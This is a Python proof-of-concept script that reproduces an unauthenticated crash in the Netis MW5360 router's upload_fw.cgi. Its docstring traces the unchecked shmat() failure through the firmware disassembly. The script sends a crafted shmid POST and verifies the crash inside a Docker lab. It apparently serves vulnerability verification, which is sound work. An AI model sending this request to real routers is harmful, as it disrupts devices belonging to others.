#!/usr/bin/env python3
"""VULN-mw5360-60-segv-uploadfw-shmid - Netis MW5360 V1.0.1.7563 upload_fw.cgi
attacker-controlled shmid -> shmat() == -1 not rejected -> SIGSEGV (CWE-252 / CWE-476).

`/cgi-bin/upload_fw.cgi` and `/cgi-bin/upload_config.cgi` are both dispatched to handler
upload_fw (0x41a940), flags == 3 in IGD_CGI_FUN_MAP (index 4), so reachable without login.

Data flow (netis.cgi.mips, MIPS32-LE):

    0041a98c..0041a9ec  get_form_value(params, "shmid") -> atoi() -> $fp+0x4c
    0041a9f0..0041aa54  get_form_value(params, "size")  -> atoi() -> $fp+0x50
    0041aa58            if a param was missing: sub_41a368(&shmid,&size) reads defaults
                        from /tmp/sharedata (fscanf "%d %d"); when the file is absent the
                        stack defaults (0) are used
    0041aab4            isUpgrade("upload_fw") -> non-zero -> continue at 0x41ab58
    0041ab88..0041ab9c  access("/tmp/uuid", 0) -> absent (default lab) -> continue
    0041ab90..0041abc8  sprintf($fp+0x54, "%s/%s", "MW5360", "RUSSIA")
    0041abd0            shmat(shmid, 0, 0) -> $fp+0x3c
    0041abec..0041abf0  lw $t8, 0x3c($fp); bnez $t8, 0x41ac50
                        >>> only "== NULL" is rejected; shmat() failure (-1) is treated
                            as a valid pointer and execution continues <<<
    0041ac50..0041ac68  ReadDataFromFile("/tmp/realsize", 0, $fp+0xd4, 8)
    0041ac70..0041ac84  ptr = (char *)shmat_ret + *(u32*)($fp+0xd4); size = *(u32*)($fp+0xd8)
    0041aca8..0041acb8  memcmp(ptr, "cr6c", 4)  -> dereferences ptr == (void *)-1 -> SIGSEGV

The vendor SIGSEGV handler (segv_handler, 0x4071d0) writes one line into /var/log/boa.log:

    ./upload_fw.cgi(segv_handler+0x40)[0x4071d0]

The CGI child dies mid-request (HTTP 200, empty body).  It also leaves
/var/tmp/lock_all.lock behind: the main() dispatch path opens that file with
O_CREAT|O_EXCL before every CGI and answers ["LOCK"] while it exists (until the
retry counter reaches 3).  boa itself stays up and serves /login.html.

Checks (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi?app=routerState reports login_flag=0 (no Cookie);
  3. control: POST upload_fw.cgi shmid=0&size=1 (existing shm segment) -> HTTP 200
     ["131"]["131"], no new segv line (shmat succeeds, memcmp on real data just fails
     magic check);
  4. trigger: POST upload_fw.cgi shmid=999999&size=1 (non-existent shmid) -> HTTP 200
     empty body and boa.log gains exactly one
     `./upload_fw.cgi(segv_handler+0x40)[0x4071d0]` line;
  5. after: /login.html still answers 200 (boa alive; only the CGI child died).

Usage:
    python3 poc/vuln-mw5360-60-segv-uploadfw-shmid.py --target http://127.0.0.1:56692
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-60-segv-uploadfw-shmid.py --target 127.0.0.1 --port 56692
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TARGET_CGI = "/cgi-bin/upload_fw.cgi"
SEGV_MARK = "segv_handler"
SEGV_LINE = "./upload_fw.cgi(segv_handler+0x40)[0x4071d0]"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, errors="replace", timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def segv_lines(container):
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if SEGV_MARK in l]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()
    form_hdr = {"Content-Type": "application/x-www-form-urlencoded"}

    # --- 1. baseline: no segv_handler line in boa.log -------------------------
    before = segv_lines(container)
    checks.add("baseline: boa.log has no segv_handler line", len(before) == 0,
               "segv_lines=%d" % len(before))

    # --- 2. unauthenticated context ------------------------------------------
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # --- 3. control: valid existing shmid 0 -> shmat succeeds, no crash ------
    st_c, body_c = http_request(base + TARGET_CGI, method="POST", data=b"shmid=0&size=1",
                                headers=form_hdr)
    after_c = segv_lines(container)
    checks.add('control: POST upload_fw.cgi shmid=0&size=1 (existing shm segment) -> '
               'HTTP 200 ["131"]["131"], no new segv',
               st_c == 200 and body_c.strip() == '["131"]["131"]' and len(after_c) == len(before),
               "HTTP %d body=%r segv_lines=%d" % (st_c, body_c.strip()[:60], len(after_c)))

    # --- 4. trigger: non-existent shmid 999999 -> shmat() = -1 -> SIGSEGV ----
    st_t, body_t = http_request(base + TARGET_CGI, method="POST", data=b"shmid=999999&size=1",
                                headers=form_hdr)
    after = segv_lines(container)
    new = after[len(after_c):]
    hits = [l for l in new if l == SEGV_LINE]
    print("trigger POST %s shmid=999999&size=1 -> HTTP %s body=%r new_segv=%r" %
          (TARGET_CGI, st_t, body_t[:40], new))
    checks.add("trigger: POST upload_fw.cgi shmid=999999&size=1 returns HTTP 200 empty body",
               st_t == 200 and body_t.strip() == "", "HTTP %s body=%r" % (st_t, body_t[:40]))
    checks.add("trigger: boa.log gains one %s line" % SEGV_LINE,
               len(hits) == 1 and len(after) == len(after_c) + 1,
               "segv_lines %d->%d new=%r" % (len(after_c), len(after), new))

    # --- 5. after: boa alive -------------------------------------------------
    st_a, _ = http_request(base + "/login.html")
    checks.add("after: /login.html still answers 200 (boa alive)", st_a == 200, "HTTP %d" % st_a)

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/upload_fw.cgi with shmid=999999&size=1 -> HTTP %s empty "
          "body and boa.log gained %r (segv lines %d->%d); control shmid=0&size=1 -> %r no segv; "
          "login_flag=%s; boa alive after (login.html HTTP %d)"
          % (st_t, hits[0] if hits else None, len(after_c), len(after),
             body_c.strip()[:24], lf, st_a))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
